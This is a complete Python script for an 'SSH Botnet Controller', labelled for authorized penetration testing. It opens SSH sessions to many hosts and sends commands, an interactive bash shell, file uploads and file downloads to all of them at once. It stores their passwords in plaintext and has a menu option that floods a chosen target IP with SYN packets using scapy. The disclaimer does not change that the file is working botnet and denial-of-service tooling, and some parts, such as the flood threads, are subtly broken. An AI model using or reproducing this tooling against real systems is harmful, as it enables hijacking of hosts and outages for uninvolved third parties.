#!/usr/bin/env python3
"""
Advanced SSH Botnet Controller for Penetration Testing

⚠️ FOR PENETRATION TESTING, AUTHORIZED ACCESS, AND EDUCATIONAL PURPOSES ONLY ⚠️

This tool is intended for:
- Authorized penetration testing
- Security research with proper authorization
- Educational purposes to learn about botnet management and SSH command execution

WARNING: Unauthorized use of botnet controllers may be illegal. Only use on systems you own
or have explicit written permission to test. Use responsibly and ethically.
"""

import sys
import os
import json
import argparse
import logging
import threading
import time
from datetime import datetime
from pathlib import Path
import hashlib

# Optional imports with fallbacks
try:
    from colorama import Fore, init, Style
    init(autoreset=True)
    HAS_COLORAMA = True
except ImportError:
    HAS_COLORAMA = False
    class Fore:
        GREEN = ''
        RED = ''
        YELLOW = ''
        CYAN = ''
        BLUE = ''
        RESET = ''
    class Style:
        RESET_ALL = ''

try:
    from pexpect import pxssh
    HAS_PEXPECT = True
except ImportError:
    HAS_PEXPECT = False
    print("Error: pexpect is required. Install with: pip install pexpect")
    sys.exit(1)

try:
    from scapy.all import *
    HAS_SCAPY = True
except ImportError:
    HAS_SCAPY = False

class SSHBotnetController:
    def __init__(self, config_file='botnet.json', log_file='botnet.log', verbose=False):
        """
        Initialize the SSH botnet controller.
        
        Args:
            config_file: Path to botnet configuration file
            log_file: Path to log file
            verbose: Enable verbose logging
        """
        self.config_file = config_file
        self.log_file = log_file
        self.botnet = []
        self.setup_logging(verbose)
        
    def setup_logging(self, verbose):
        """Setup logging configuration."""
        try:
            level = logging.DEBUG if verbose else logging.INFO
            logging.basicConfig(
                level=level,
                format='%(asctime)s - %(levelname)s - %(message)s',
                handlers=[
                    logging.FileHandler(self.log_file),
                    logging.StreamHandler(sys.stdout)
                ]
            )
            self.logger = logging.getLogger(__name__)
        except Exception as e:
            print(f"Error setting up logging: {e}")
            self.logger = None
    
    def log(self, message, level='info'):
        """Log a message."""
        if self.logger:
            if level == 'error':
                self.logger.error(message)
            elif level == 'warning':
                self.logger.warning(message)
            else:
                self.logger.info(message)
    
    def print_colored(self, message, color=''):
        """Print colored message."""
        if HAS_COLORAMA:
            print(color + message + Fore.RESET)
        else:
            print(message)
    
    def clear_screen(self):
        """Clear the screen."""
        os.system('clear' if os.name != 'nt' else 'cls')
    
    def display_menu(self):
        """Display the main menu."""
        self.print_colored("\n" + "="*60, Fore.CYAN)
        self.print_colored("SSH Botnet Controller", Fore.GREEN)
        self.print_colored("="*60, Fore.CYAN)
        self.print_colored("1. List Bots", Fore.GREEN)
        self.print_colored("2. Run Command (All Bots)", Fore.GREEN)
        self.print_colored("3. Interactive Bash (All Bots)", Fore.GREEN)
        self.print_colored("4. Add Bot", Fore.GREEN)
        self.print_colored("5. Remove Bot", Fore.GREEN)
        self.print_colored("6. Test Bot Connection", Fore.GREEN)
        self.print_colored("7. Execute Command on Specific Bot", Fore.GREEN)
        self.print_colored("8. Upload File to Bots", Fore.GREEN)
        self.print_colored("9. Download File from Bots", Fore.GREEN)
        self.print_colored("10. DDoS Attack (Authorized Testing Only)", Fore.YELLOW)
        self.print_colored("11. Save Botnet", Fore.BLUE)
        self.print_colored("12. Load Botnet", Fore.BLUE)
        self.print_colored("13. Export Botnet Config", Fore.BLUE)
        self.print_colored("0. Exit", Fore.RED)
        self.print_colored("="*60, Fore.CYAN)
    
    def connect_ssh(self, host, port, user, password, timeout=10):
        """
        Connect to SSH server.
        
        Args:
            host: SSH server hostname or IP
            port: SSH port number
            user: Username
            password: Password
            timeout: Connection timeout in seconds
            
        Returns:
            SSH session object or None
        """
        try:
            s = pxssh.pxssh(timeout=timeout, encoding='utf-8')
            s.login(host, user, password, port=int(port))
            self.log(f"Successfully connected to {host}:{port}")
            return s
        except pxssh.ExceptionPxssh as e:
            self.print_colored(f"[!] Error connecting to {host}:{port} - {str(e)}", Fore.RED)
            self.log(f"SSH connection error to {host}:{port}: {e}", 'error')
            return None
        except Exception as e:
            self.print_colored(f"[!] Error connecting to {host}:{port} - {str(e)}", Fore.RED)
            self.log(f"Connection error to {host}:{port}: {e}", 'error')
            return None
    
    def send_command(self, session, cmd, timeout=30):
        """
        Send a command to SSH session.
        
        Args:
            session: SSH session object
            cmd: Command to execute
            timeout: Command timeout in seconds
            
        Returns:
            Command output (str)
        """
        try:
            session.sendline(cmd)
            session.prompt(timeout=timeout)
            output = session.before.decode('utf-8', errors='ignore')
            return output.strip()
        except Exception as e:
            self.log(f"Error sending command: {e}", 'error')
            return f"Error: {str(e)}"
    
    def botnet_command(self, command, bot_filter=None):
        """
        Execute command on all bots or filtered bots.
        
        Args:
            command: Command to execute
            bot_filter: Optional function to filter bots
        """
        if not self.botnet:
            self.print_colored("[!] Error: No bots available.", Fore.RED)
            return
        
        bots_to_execute = self.botnet
        if bot_filter:
            bots_to_execute = [b for b in self.botnet if bot_filter(b)]
        
        if not bots_to_execute:
            self.print_colored("[!] No bots match the filter criteria.", Fore.RED)
            return
        
        self.print_colored(f"\n[+] Executing command on {len(bots_to_execute)} bot(s): {command}", Fore.CYAN)
        self.log(f"Executing command '{command}' on {len(bots_to_execute)} bots")
        
        results = []
        for client in bots_to_execute:
            if 'session' in client and client['session']:
                try:
                    output = self.send_command(client['session'], command)
                    result = {
                        'host': client['host'],
                        'success': True,
                        'output': output
                    }
                    results.append(result)
                    self.print_colored(f"\n[+] Output from {client['host']}", Fore.GREEN)
                    print("<<< " + output)
                except Exception as e:
                    result = {
                        'host': client['host'],
                        'success': False,
                        'error': str(e)
                    }
                    results.append(result)
                    self.print_colored(f"[!] Error executing command on {client['host']}: {e}", Fore.RED)
            else:
                self.print_colored(f"[!] Error: No active session for {client['host']}", Fore.RED)
        
        return results
    
    def add_client(self, host, port, user, password):
        """
        Add a new client to the botnet.
        
        Args:
            host: SSH hostname or IP
            port: SSH port
            user: Username
            password: Password
        """
        # Check if bot already exists
        for client in self.botnet:
            if client['host'] == host and client['port'] == port:
                self.print_colored(f"[!] Bot {host}:{port} already exists.", Fore.YELLOW)
                return False
        
        session = self.connect_ssh(host, port, user, password)
        if session:
            client_info = {
                'host': host,
                'port': port,
                'user': user,
                'password': password,
                'session': session,
                'added_at': datetime.now().isoformat(),
                'last_command': None
            }
            self.botnet.append(client_info)
            self.print_colored(f"[+] Bot {host}:{port} added successfully.", Fore.GREEN)
            self.log(f"Added bot {host}:{port}")
            return True
        else:
            self.print_colored("[!] Failed to add bot.", Fore.RED)
            return False
    
    def remove_client(self, host, port):
        """Remove a client from the botnet."""
        for i, client in enumerate(self.botnet):
            if client['host'] == host and client['port'] == port:
                try:
                    if 'session' in client and client['session']:
                        client['session'].logout()
                except:
                    pass
                del self.botnet[i]
                self.print_colored(f"[+] Bot {host}:{port} removed.", Fore.GREEN)
                self.log(f"Removed bot {host}:{port}")
                return True
        self.print_colored(f"[!] Bot {host}:{port} not found.", Fore.RED)
        return False
    
    def test_connection(self, host, port):
        """Test connection to a specific bot."""
        for client in self.botnet:
            if client['host'] == host and client['port'] == port:
                if 'session' in client and client['session']:
                    try:
                        output = self.send_command(client['session'], 'echo "Connection test successful"')
                        self.print_colored(f"[+] Connection to {host}:{port} is active.", Fore.GREEN)
                        return True
                    except:
                        self.print_colored(f"[!] Connection to {host}:{port} is dead.", Fore.RED)
                        return False
        self.print_colored(f"[!] Bot {host}:{port} not found.", Fore.RED)
        return False
    
    def execute_on_bot(self, host, port, command):
        """Execute command on a specific bot."""
        for client in self.botnet:
            if client['host'] == host and client['port'] == port:
                if 'session' in client and client['session']:
                    output = self.send_command(client['session'], command)
                    self.print_colored(f"\n[+] Output from {host}:{port}", Fore.GREEN)
                    print("<<< " + output)
                    return output
                else:
                    self.print_colored(f"[!] No active session for {host}:{port}", Fore.RED)
                    return None
        self.print_colored(f"[!] Bot {host}:{port} not found.", Fore.RED)
        return None
    
    def upload_file(self, local_path, remote_path):
        """Upload file to all bots using SCP."""
        if not os.path.exists(local_path):
            self.print_colored(f"[!] File not found: {local_path}", Fore.RED)
            return
        
        self.print_colored(f"[+] Uploading {local_path} to all bots...", Fore.CYAN)
        for client in self.botnet:
            if 'session' in client and client['session']:
                try:
                    # Use scp command through SSH
                    cmd = f"cat > {remote_path} << 'EOF'\n"
                    with open(local_path, 'r') as f:
                        cmd += f.read()
                    cmd += "\nEOF"
                    self.send_command(client['session'], cmd)
                    self.print_colored(f"[+] Uploaded to {client['host']}", Fore.GREEN)
                except Exception as e:
                    self.print_colored(f"[!] Upload failed to {client['host']}: {e}", Fore.RED)
    
    def download_file(self, remote_path, local_path):
        """Download file from all bots."""
        self.print_colored(f"[+] Downloading {remote_path} from all bots...", Fore.CYAN)
        for client in self.botnet:
            if 'session' in client and client['session']:
                try:
                    output = self.send_command(client['session'], f"cat {remote_path}")
                    file_path = f"{local_path}.{client['host']}"
                    with open(file_path, 'w') as f:
                        f.write(output)
                    self.print_colored(f"[+] Downloaded from {client['host']} to {file_path}", Fore.GREEN)
                except Exception as e:
                    self.print_colored(f"[!] Download failed from {client['host']}: {e}", Fore.RED)
    
    def ddos_attack(self, target_ip, target_port=80, duration=10):
        """
        Perform DDoS attack (for authorized testing only).
        
        Args:
            target_ip: Target IP address
            target_port: Target port
            duration: Attack duration in seconds
        """
        if not HAS_SCAPY:
            self.print_colored("[!] Scapy is required for DDoS attack. Install with: pip install scapy", Fore.RED)
            return
        
        self.print_colored(f"\n[!] WARNING: DDoS Attack Mode", Fore.YELLOW)
        self.print_colored(f"[!] Target: {target_ip}:{target_port}", Fore.YELLOW)
        self.print_colored(f"[!] Duration: {duration} seconds", Fore.YELLOW)
        confirm = input("Are you sure you want to proceed? (yes/no): ")
        
        if confirm.lower() != 'yes':
            self.print_colored("[!] Attack cancelled.", Fore.RED)
            return
        
        self.print_colored(f"[+] Starting DDoS attack on {target_ip}:{target_port}...", Fore.RED)
        self.log(f"DDoS attack started on {target_ip}:{target_port} for {duration} seconds")
        
        def attack_thread():
            ip = IP(dst=target_ip)
            tcp = TCP(sport=RandShort(), dport=target_port, flags="S")
            raw = Raw(b"X" * 1024)
            p = ip / tcp / raw
            send(p, loop=1, verbose=0)
        
        threads = []
        for client in self.botnet:
            thread = threading.Thread(target=attack_thread, daemon=True)
            thread.start()
            threads.append(thread)
        
        time.sleep(duration)
        self.print_colored("[+] Attack completed.", Fore.GREEN)
    
    def save_botnet(self):
        """Save botnet configuration to file."""
        try:
            botnet_data = []
            for client in self.botnet:
                botnet_data.append({
                    'host': client['host'],
                    'port': client['port'],
                    'user': client['user'],
                    'password': client['password'],
                    'added_at': client.get('added_at', datetime.now().isoformat())
                })
            
            with open(self.config_file, 'w') as f:
                json.dump(botnet_data, f, indent=2)
            
            self.print_colored(f"[+] Botnet saved to {self.config_file}", Fore.GREEN)
            self.log(f"Saved {len(botnet_data)} bots to {self.config_file}")
            return True
        except Exception as e:
            self.print_colored(f"[!] Error saving botnet: {e}", Fore.RED)
            return False
    
    def load_botnet(self):
        """Load botnet configuration from file."""
        try:
            if not os.path.exists(self.config_file):
                self.botnet = []
                return
            
            with open(self.config_file, 'r') as f:
                botnet_data = json.load(f)
            
            self.botnet = []
            for client_data in botnet_data:
                session = self.connect_ssh(
                    client_data['host'],
                    client_data['port'],
                    client_data['user'],
                    client_data['password']
                )
                if session:
                    client_data['session'] = session
                    client_data['added_at'] = client_data.get('added_at', datetime.now().isoformat())
                    self.botnet.append(client_data)
                    self.print_colored(f"[+] Reconnected to bot {client_data['host']}:{client_data['port']}", Fore.GREEN)
                else:
                    self.print_colored(f"[!] Failed to reconnect to bot {client_data['host']}:{client_data['port']}", Fore.RED)
            
            self.log(f"Loaded {len(self.botnet)} bots from {self.config_file}")
        except FileNotFoundError:
            self.botnet = []
        except Exception as e:
            self.print_colored(f"[!] Error loading botnet: {e}", Fore.RED)
            self.botnet = []
    
    def export_config(self, export_file):
        """Export botnet configuration (without passwords)."""
        try:
            export_data = []
            for client in self.botnet:
                export_data.append({
                    'host': client['host'],
                    'port': client['port'],
                    'user': client['user'],
                    'added_at': client.get('added_at', '')
                })
            
            with open(export_file, 'w') as f:
                json.dump(export_data, f, indent=2)
            
            self.print_colored(f"[+] Configuration exported to {export_file}", Fore.GREEN)
            return True
        except Exception as e:
            self.print_colored(f"[!] Error exporting config: {e}", Fore.RED)
            return False
    
    def list_bots(self):
        """List all bots in the botnet."""
        if not self.botnet:
            self.print_colored("Botnet is empty.", Fore.RED)
            return
        
        self.print_colored(f"\n[+] Botnet contains {len(self.botnet)} bot(s):", Fore.CYAN)
        for i, client in enumerate(self.botnet, 1):
            status = "ACTIVE" if 'session' in client and client['session'] else "INACTIVE"
            status_color = Fore.GREEN if status == "ACTIVE" else Fore.RED
            self.print_colored(f"\n{i}. {client['host']}:{client['port']} ({client['user']}) - {status}", status_color)
            if 'added_at' in client:
                print(f"   Added: {client['added_at']}")
    
    def interactive_bash(self):
        """Interactive bash mode for all bots."""
        if not self.botnet:
            self.print_colored("[!] Error: No bots available.", Fore.RED)
            return
        
        self.print_colored("\n[+] Interactive Bash Mode (type 'exit' to quit)", Fore.CYAN)
        while True:
            try:
                bash_command = input(">>> ")
                if bash_command.lower() == 'exit':
                    break
                self.botnet_command(f"bash -c '{bash_command}'")
            except KeyboardInterrupt:
                break
            except Exception as e:
                self.print_colored(f"[!] Error: {e}", Fore.RED)
    
    def run(self):
        """Main interactive loop."""
        self.load_botnet()
        
        while True:
            try:
                self.display_menu()
                option = input(Fore.YELLOW + "Enter option: " if HAS_COLORAMA else "Enter option: ")
                
                if option == '1':
                    self.list_bots()
                elif option == '2':
                    if not self.botnet:
                        self.print_colored("[!] Error: No bots available.", Fore.RED)
                        continue
                    command = input("Enter command to run: ")
                    if command:
                        self.botnet_command(command)
                elif option == '3':
                    self.interactive_bash()
                elif option == '4':
                    host = input("Enter bot IP address: ")
                    port = input("Enter SSH port (default 22): ") or "22"
                    user = input("Enter username: ")
                    password = input("Enter password: ")
                    if self.add_client(host, port, user, password):
                        self.save_botnet()
                elif option == '5':
                    if not self.botnet:
                        self.print_colored("[!] Error: No bots available.", Fore.RED)
                        continue
                    self.list_bots()
                    host = input("Enter bot IP to remove: ")
                    port = input("Enter bot port to remove: ")
                    if self.remove_client(host, port):
                        self.save_botnet()
                elif option == '6':
                    if not self.botnet:
                        self.print_colored("[!] Error: No bots available.", Fore.RED)
                        continue
                    host = input("Enter bot IP to test: ")
                    port = input("Enter bot port to test: ")
                    self.test_connection(host, port)
                elif option == '7':
                    if not self.botnet:
                        self.print_colored("[!] Error: No bots available.", Fore.RED)
                        continue
                    host = input("Enter bot IP: ")
                    port = input("Enter bot port: ")
                    command = input("Enter command: ")
                    self.execute_on_bot(host, port, command)
                elif option == '8':
                    if not self.botnet:
                        self.print_colored("[!] Error: No bots available.", Fore.RED)
                        continue
                    local_path = input("Enter local file path: ")
                    remote_path = input("Enter remote file path: ")
                    self.upload_file(local_path, remote_path)
                elif option == '9':
                    if not self.botnet:
                        self.print_colored("[!] Error: No bots available.", Fore.RED)
                        continue
                    remote_path = input("Enter remote file path: ")
                    local_path = input("Enter local save path: ")
                    self.download_file(remote_path, local_path)
                elif option == '10':
                    if not self.botnet:
                        self.print_colored("[!] Error: No bots available.", Fore.RED)
                        continue
                    target_ip = input("Enter target IP: ")
                    target_port = input("Enter target port (default 80): ") or "80"
                    duration = input("Enter duration in seconds (default 10): ") or "10"
                    try:
                        self.ddos_attack(target_ip, int(target_port), int(duration))
                    except ValueError:
                        self.print_colored("[!] Invalid port or duration.", Fore.RED)
                elif option == '11':
                    self.save_botnet()
                elif option == '12':
                    self.load_botnet()
                elif option == '13':
                    export_file = input("Enter export filename: ") or "botnet_export.json"
                    self.export_config(export_file)
                elif option == '0':
                    self.save_botnet()
                    self.print_colored("\n[+] Exiting...", Fore.GREEN)
                    break
                else:
                    self.print_colored("Invalid option. Please choose a valid option.", Fore.RED)
            
            except KeyboardInterrupt:
                self.print_colored("\n[!] Interrupted. Saving botnet...", Fore.YELLOW)
                self.save_botnet()
                break
            except Exception as e:
                self.print_colored(f"[!] Error: {e}", Fore.RED)
                self.log(f"Error in main loop: {e}", 'error')

def main():
    """Main function."""
    parser = argparse.ArgumentParser(
        description='Advanced SSH Botnet Controller for Penetration Testing',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
⚠️ FOR PENETRATION TESTING, AUTHORIZED ACCESS, AND EDUCATIONAL PURPOSES ONLY ⚠️

Examples:
  python3 ssh_btonet.py
  python3 ssh_btonet.py --config my_botnet.json --verbose
        """
    )
    
    parser.add_argument(
        '--config', '-c',
        type=str,
        default='botnet.json',
        help='Botnet configuration file (default: botnet.json)'
    )
    
    parser.add_argument(
        '--log', '-l',
        type=str,
        default='botnet.log',
        help='Log file (default: botnet.log)'
    )
    
    parser.add_argument(
        '--verbose', '-v',
        action='store_true',
        help='Enable verbose logging'
    )
    
    args = parser.parse_args()
    
    # Create and run controller
    controller = SSHBotnetController(
        config_file=args.config,
        log_file=args.log,
        verbose=args.verbose
    )
    
    try:
        controller.run()
    except KeyboardInterrupt:
        print("\n[!] Shutting down...")
        controller.save_botnet()
        sys.exit(0)

if __name__ == '__main__':
    main()
